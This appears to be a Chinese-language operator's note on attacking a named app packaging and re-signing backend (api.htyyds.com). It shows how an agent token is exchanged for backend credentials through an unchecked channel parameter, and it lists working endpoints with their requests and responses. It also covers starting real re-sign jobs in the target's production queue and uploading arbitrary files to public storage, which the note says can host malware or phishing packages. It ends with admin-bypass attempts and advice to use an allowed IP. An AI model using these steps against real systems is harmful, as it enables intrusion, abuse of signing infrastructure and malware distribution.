# houtu 打包/重签后台（api.htyyds.com）实战 — 2026-10 九游系

同族平台（`/agent` + `/site` + `/page/fd`）的代理账号不仅能进代理后台，还能换到**整个品牌的 APP 打包/重签后台**凭证。

## 1. 凭证换取（agent token 即可）

```
POST /agent/api/v1/appPackage/getResignAuth  {"channelCode":"<siteId>"}
→ {"key":"<32hex>","token":"<base64>","api":"https://api.htyyds.com","iosWhite":"0"}
```

- `channelCode` **不校验归属**：填站点 ID 就发一套后台 API 凭证
- 调用：请求头 `<key>: <token>`（header 名就是 key 本身），base = 返回的 `api`
- 无凭证基线：`{"code":-3,"message":"重签验证错误"}`（用于确认校验真的在）
- CORS `access-control-allow-headers` 会把 key 明文列出来，可直接确认头名

## 2. 两个后端，两种指纹

| 前缀 | 后端 | 404 指纹 |
|---|---|---|
| `/houtu/*` | Spring Boot | `{"timestamp":"...","status":404,"error":"Not Found","path":"..."}` |
| `/loginresign/*` | Go 网关 | 纯文本 `404 page not found`；成功体 `{"code":0,"data":{...},"message":"ok"}` |

同一功能两边可能都有（如 `resign/getSiteRecords`），路径前缀不同 = 两套鉴权中间件，值得分别试。

## 3. channel 面（有凭证就能用，实测）

```
GET  /houtu/channel/project/lastVersion?siteId=<siteId>
     → 项目清单 [{projectId, projectName, projectLastVersion, projectPlatform}]  ← 品牌×平台全枚举
GET  /houtu/channel/resign/queryTime?resignTaskId=<id>
     → 重签中回 503「应用正在重签中,请耐心稍等」（= 任务真的在跑）
POST /houtu/channel/resign/apply  {projectId, projectSiteId:<siteId>, channelCode, projectPlatform:"Android"}
     → {"code":0,"data":{"resignTaskId":"<id>","estimatedCompletionSeconds":15850}}
POST /houtu/channel/resign/queryHistoryChannel  {channelCode, pageNum, pageSize}
POST /houtu/channel/file/upload  (multipart: file)
     → {"data":{"fileName":"<uuid>.<ext>","fileUrl":"https://dapp.<cdn>/channel-reisign-files/<uuid>.<ext>"}}
POST /loginresign/houtu/channel/resign/getSiteRecords {sid:<projectId>, siteId, channelCode}
```

### 3.1 上传
- 无扩展名/类型校验，直落生产 S3（响应/回源带 `x-amz-*`），公网可读
- `.html` 以 `application/octet-stream` 下发（强制下载）→ **不成存储型 XSS**，但可在自有域名挂马/放包做钓鱼分发
- 用途：给 resign 流水线喂文件、验证上传落点、留「任意文件写生产」证据

### 3.2 apply 错误阶梯（必按顺序喂，别空值回填）
```
{}                                    → projectId 不可为空
{projectId}                           → projectSiteId 不可为空
{projectId, projectSiteId}            → projectPlatform 不可为空
{projectId, projectSiteId, projectPlatform:"Android"} → code:0 起任务
```
坑：写自动爬阶梯的循环时，把缺失字段回填成空串会原地死循环（错误永远是同一个）；必须按字段给语义默认值（id 类回填 siteId，platform 回填 `Android`）。

## 4. admin 面（403，未破）

后台 UI：`https://<api>/` → `/js/main.<hash>.js`（Vue，~950KB），从中挖到 **87 个 `/houtu/admin/*`**：

- `admin/site/getPageList|add|update|changeStatus`（站点管理）
- `admin/apple/account/listAll|add|update`（**苹果开发者账号**）
- `admin/apple/Certificate/listAll|add|update`（**苹果签名证书**）
- `admin/android/profile/listAll`（安卓签名）
- `admin/file/upload`、`admin/resign/apply`、`admin/user/login`

实测 **403 openresty**（HTML 403 页），Spring 侧完全没有响应 → 边缘拦截。

### 4.1 绕过矩阵（全灭，别再重复）
| 手段 | 结果 |
|---|---|
| `/houtu/Admin/...` | 过边缘，Spring 404（映射**大小写敏感**）|
| `%61dmin` / `a%64min` / `ad%6din` / `admi%6e` / 全编码 | 403（边缘先解码再匹配）|
| `%2561dmin` 双层编码 | 过边缘，Spring 404（解出来是字面 `%61dmin`）|
| `/houtu/admin;/...`、`/houtu/admin/.;/`、`/./admin/`、`admin%2F` | 403 |
| 路径参数/尾随空格/`;.css` | 403 |
| `/loginresign/houtu/admin/*` | 404 page not found（Go 网关无此路由）|
| `www.api.<域名>` | 502（另一上游未起）|
| `/houtu/actuator/*`、`/houtu/v3/api-docs`、`/swagger-ui` | 404 |

结论写法：这是**解码后按前缀的 IP 白名单**，编码/大小写类结构上无效；正确方向是换允许的出口 IP（境内/办公网）或找源站，不要在编码矩阵上耗时间。

## 5. 报告口径
- 「代理账号 → 打包后台」要按**能力**写：列全部项目、任意文件写生产、真实起一次重签任务（给 resignTaskId + queryTime 的「重签中」回显），三条任一都能单独定级
- 重签任务会在对方生产队列里跑（本例 ETA 4h+），别静默挂一堆；起一个做证据即可

## 6. 配套工具（本次落地，路径可改）
`sign.js`（WASM 签名器，Node 手搓 wasm-bindgen 胶水）、`sign.wasm`、`enc.js` + `mcrypt.py`（AES 信封）、`mclient2.py`（会员签名客户端）、`houtu_main.js`（后台 SPA）。
